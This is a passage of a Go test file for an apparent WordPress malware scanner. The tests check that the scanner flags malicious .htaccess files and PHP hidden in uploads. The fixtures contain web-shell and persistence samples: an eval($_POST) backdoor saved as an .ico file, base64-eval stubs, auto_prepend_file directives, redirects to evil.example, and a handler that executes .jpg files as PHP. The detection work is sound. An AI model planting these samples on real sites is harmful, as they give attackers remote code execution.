		}
		for i, w := range want {
			if !strings.Contains(fs[i].Severity.String()+" "+fs[i].Message, w) || !strings.Contains(fs[i].Message, "/tmp/x.php") {
				t.Errorf("%s: want %q in\n%s", c.ID(), w, messages(fs[i:i+1]))
			}
		}
	}
	check(NewContentMalware(nil), "critical malware signature: an .htaccess", "critical 2 .htaccess files")
	check(NewUploadsPHP(nil), "critical 2 .htaccess files in uploads")
	for _, d := range dirs {
		write(t, filepath.Join(site.ContentDir, filepath.FromSlash(d), ".htaccess"), prepend)
	}
	check(NewContentMalware(nil), "critical malware signature", "high auto_prepend_file", "high auto_prepend_file")
	check(NewUploadsPHP(nil), "high auto_prepend_file", "high auto_prepend_file")

	// The summary of what is left out is as serious as the worst of it.
	var hits []htaccessHit
	for i := 0; i < maxDetailed+2; i++ {
		hits = append(hits, htaccessHit{path: fmt.Sprint(i), verdict: htaccessVerdict{severity: findings.High}, message: "m"})
	}
	out := reportHtaccess(hits, findings.Finding{}, "", "")
	if last := out[len(out)-1]; len(out) != maxDetailed+1 || last.Severity != findings.High {
		t.Errorf("summary:\n%s", messages(out))
	}
}

// Directories that are not scanned for malware still have their .htaccess
// files read.
func TestHtaccessSkippedDirectories(t *testing.T) {
	root := t.TempDir()
	site := classicSite(root)
	for i, d := range []string{"cache/page", "upgrade", "plugins/wordfence/lib", "plugins/shop/node_modules/x"} {
		write(t, filepath.Join(site.ContentDir, filepath.FromSlash(d), ".htaccess"), fmt.Sprintf("php_value auto_prepend_file /tmp/%d.php\n", i))
		write(t, filepath.Join(site.ContentDir, filepath.FromSlash(d), "x.php"), "<?php @eval(base64_decode('...'));")
	}
	write(t, filepath.Join(site.ContentDir, "plugins", "xyz", "x.php"), "<?php @eval(base64_decode('...'));")
	fs, err := NewContentMalware(nil).Run(context.Background(), site)
	identified(t, fs)
	if err != nil || len(fs) != 5 {
		t.Errorf("expected 4 .htaccess files and the plugin after them: %v\n%s", err, messages(fs))
	}
}

// An unreachable database is tried once for all the checks, and the missing
// addresses of a network are not taken for other sites.
func TestSiteHosts(t *testing.T) {
	site := func(config string) discovery.Site {
		root := t.TempDir()
		write(t, filepath.Join(root, "wp-config.php"), "<?php\ndefine( 'WP_HOME', 'https://www.example.org/blog' );\n"+config)
		s := classicSite(root)
		s.ConfigFiles = []string{filepath.Join(root, "wp-config.php")}
		return s
	}
	h := &siteHosts{}
	ctx, cancel := context.WithCancel(context.Background())
	if got, complete := h.get(ctx, site("")); len(got) != 1 || got[0] != "www.example.org" || !complete {
		t.Errorf("hosts = %v, %v", got, complete)
	}
	network := site("define( 'MULTISITE', true );\n")
	if got, complete := h.get(ctx, network); len(got) != 1 || complete {
		t.Errorf("network without database: %v, %v", got, complete)
	}
	if _, ok := h.known[network.WebRoot]; !ok {
		t.Error("a failed lookup must be remembered")
	}
	write(t, filepath.Join(network.WebRoot, ".htaccess"), googleRedirect)
	write(t, filepath.Join(network.ContentDir, "index.php"), "<?php\n")
	if fs, err := NewContentMalware(nil).Run(ctx, network); err != nil || len(fs) != 1 || fs[0].Severity != findings.Medium {
		t.Errorf("network without database: %v\n%s", err, messages(fs))
	}
	cancel()
	other := site("define( 'MULTISITE', true );\n")
	h.get(ctx, other)
	if _, ok := h.known[other.WebRoot]; ok {
		t.Error("the answer of a cancelled lookup must not be kept")
	}
	write(t, filepath.Join(other.WebRoot, ".htaccess"), googleRedirect)
	if fs, err := NewContentMalware(nil).Run(ctx, other); err == nil || len(fs) != 0 {
		t.Errorf("a cancelled scan must not accuse the site: %v\n%s", err, messages(fs))
	}
}

// Files already found hiding PHP are not forgotten when a later scan stops
// before reaching them: they are older than its mark.
func TestUploadsInterrupted(t *testing.T) {
	env := NewEnv()
	env.StateDir = t.TempDir()
	site := classicSite(t.TempDir())
	write(t, filepath.Join(site.ContentDir, "uploads", "z.ico"), "<?php eval($_POST['x']);")
	u := NewUploadsPHP(env)
	run := func(ctx context.Context) int {
		fs, _ := u.Run(ctx, site)
		identified(t, fs)
		// As if the last complete check had been later than the file.
		state := loadUploadsState(siteCachePath(u.dir, site.WebRoot))
		state.Checked = time.Now().Add(time.Hour).UnixNano()
		writeGob(state.path, *state)
		return len(fs)
	}
	if n := run(context.Background()); n != 1 {
		t.Fatalf("first scan: %d findings", n)
	}
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	run(ctx)
	if n := run(context.Background()); n != 1 {
		t.Errorf("after an interrupted scan: %d findings, want 1", n)
	}
	// A deleted file is not remembered, even if no scan is ever complete.
	if err := os.Remove(filepath.Join(site.ContentDir, "uploads", "z.ico")); err != nil {
		t.Fatal(err)
	}
	run(ctx)
	if state := loadUploadsState(siteCachePath(u.dir, site.WebRoot)); len(state.Flagged) != 0 {
		t.Errorf("deleted files still remembered: %v", state.Flagged)
	}
}

// Every place the issue lists, each file reported once, by one check.
func TestHtaccessPlaces(t *testing.T) {
	const prepend = "php_value auto_prepend_file /tmp/x.php\n"
	for rel, check := range map[string]string{
		".htaccess":                            "content-malware",
		"wp-content/.htaccess":                 "content-malware",
		"wp-content/plugins/shop/.htaccess":    "content-malware",
		"wp-content/uploads/.htaccess":         "uploads-php",
		"wp-content/uploads/2026/01/.htaccess": "uploads-php",
	} {
		for name, content := range map[string]string{
			"prepend": prepend, "redirect": googleRedirect, "handler": "AddHandler application/x-httpd-php .jpg\n",
			"all": prepend + googleRedirect + "AddHandler application/x-httpd-php .jpg\n",
		} {
			root := t.TempDir()
			path := filepath.Join(root, filepath.FromSlash(rel))
			write(t, filepath.Join(root, "wp-content", "index.php"), "<?php // Silence is golden.\n")
			write(t, path, content)
			write(t, filepath.Join(root, "wp-config.php"), "<?php\ndefine( 'WP_HOME', 'https://example.com' );\n")
			site := classicSite(root)
			site.ConfigFiles = []string{filepath.Join(root, "wp-config.php")}
			rep := Run(context.Background(), discovery.Result{Sites: []discovery.Site{site}},
				[]Check{NewUploadsPHP(nil), NewContentMalware(nil)})
			if len(rep.Errors) > 0 {
				t.Errorf("%s, %s: %v", rel, name, rep.Errors)
			}
			if fs := rep.Findings; len(fs) != 1 || fs[0].Check != check || fs[0].Path != path ||
				fs[0].Severity != findings.High || fs[0].Category != findings.Compromise {
				t.Errorf("%s, %s: expected one high finding of %s:\n%s", rel, name, check, messages(fs))
			}
		}
	}
}

func TestHtaccessWebRoot(t *testing.T) {
	root := t.TempDir()
	path := filepath.Join(root, ".htaccess")
	site := classicSite(root)
	run := func() ([]findings.Finding, error) {
		return NewContentMalware(nil).Run(context.Background(), site)
	}
	if err := os.MkdirAll(site.ContentDir, 0o755); err != nil {
		t.Fatal(err)
	}

	write(t, path, lockHtaccess)
	if fs, err := run(); err != nil || len(fs) != 1 || fs[0].Severity != findings.Critical {
		t.Errorf("allow-list: %v\n%s", err, messages(fs))
	}
	write(t, path, lockHtaccess+"\n"+googleRedirect)
	if fs, err := run(); err != nil || len(fs) != 1 || fs[0].Severity != findings.Critical || !strings.Contains(fs[0].Message, "evil.example") {
		t.Errorf("allow-list and redirect: %v\n%s", err, messages(fs))
	}

	// The site's own domain comes from the configuration.
	write(t, filepath.Join(root, "wp-config.php"), "<?php\ndefine( 'WP_HOME', 'https://evil.example' );\n")
	site.ConfigFiles = []string{filepath.Join(root, "wp-config.php")}
	write(t, path, googleRedirect)
	if fs, err := run(); err != nil || len(fs) != 0 {
		t.Errorf("redirect to the site itself: %v\n%s", err, messages(fs))
	}

	// Without a content directory the web root is still checked.
	write(t, path, "php_value auto_prepend_file /tmp/x.php\n")
	noContent := site
	noContent.ContentDir = ""
	if fs, err := NewContentMalware(nil).Run(context.Background(), noContent); err == nil || len(fs) != 1 {
		t.Errorf("no content directory: %v\n%s", err, messages(fs))
	}

	// A link is followed, as Apache does.
	target := filepath.Join(t.TempDir(), "shared")
	if err := os.Rename(path, target); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(target, path); err != nil {
		t.Skip(err)
	}
	if fs, err := run(); err != nil || len(fs) != 1 {
		t.Errorf("link: %v\n%s", err, messages(fs))
	}
}

func TestHtaccessNotChecked(t *testing.T) {
	for _, rel := range []string{".htaccess", "wp-content/.htaccess", "wp-content/uploads/.htaccess"} {
		run := func(site discovery.Site) ([]findings.Finding, error) {
			if strings.Contains(rel, "uploads") {
				return UploadsPHP{}.Run(context.Background(), site)
			}
			return NewContentMalware(nil).Run(context.Background(), site)
		}
		root := t.TempDir()
		path := filepath.Join(root, filepath.FromSlash(rel))
		write(t, filepath.Join(root, "wp-content", "index.php"), "<?php\n")
		// Padding does not hide what is at the beginning or at the end, and
		// the gap names the file.
		filler := strings.Repeat("# filler\n", maxHtaccess/9+1)
		for _, content := range []string{lockHtaccess + "\n" + filler, filler + "php_value auto_prepend_file /tmp/x.php\n"} {
			write(t, path, content)
			fs, err := run(classicSite(root))
			if len(fs) != 1 || err == nil || !strings.Contains(err.Error(), rel) || strings.Contains(err.Error(), root) || !strings.Contains(err.Error(), "larger than 1.0 MB") {
				t.Errorf("%s, large file: %v\n%s", rel, err, messages(fs))
			}
		}
		if os.Geteuid() == 0 {
			continue // root reads everything
		}
		write(t, path, "# x\n")
		if err := os.Chmod(path, 0); err != nil {
			t.Fatal(err)
		}
		if _, err := run(classicSite(root)); err == nil {
			t.Errorf("%s: an unreadable file must be reported as not checked", rel)
		}
	}
}

// Links that lead nowhere or to a pipe do not stop the scan, and a gap about
// an .htaccess does not make the next scan read all of uploads again.
func TestHtaccessLinks(t *testing.T) {
	env := NewEnv()
	env.StateDir = t.TempDir()
	site := classicSite(t.TempDir())
	up := filepath.Join(site.ContentDir, "uploads")
	write(t, filepath.Join(up, "a.jpg"), "image")
	if err := os.Symlink(".htaccess", filepath.Join(up, ".htaccess")); err != nil {
		t.Skip(err)
	}
	u := NewUploadsPHP(env)
	if _, err := u.Run(context.Background(), site); err == nil || !strings.Contains(err.Error(), ".htaccess") {
		t.Errorf("a link to itself must be reported: %v", err)
	}
	if loadUploadsState(siteCachePath(u.dir, site.WebRoot)).Checked == 0 {
		t.Error("the check of the media files was complete")
	}
	// A file of /proc says it is empty, and reading it may wait forever.
	if _, err := os.Stat("/proc/kmsg"); err == nil {
		link := filepath.Join(up, "proc", ".htaccess")
		os.Mkdir(filepath.Dir(link), 0o755)
		os.Symlink("/proc/kmsg", link)
		done := make(chan struct{})
		go func() { reviewerFor().verdict(link); close(done) }()
		select {
		case <-done:
		case <-time.After(5 * time.Second):
			t.Error("reading a link to /proc/kmsg does not return")
		}
	}

	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if _, err := u.Run(ctx, site); err == nil {
		t.Error("a cancelled scan of uploads must say so")
	}
}
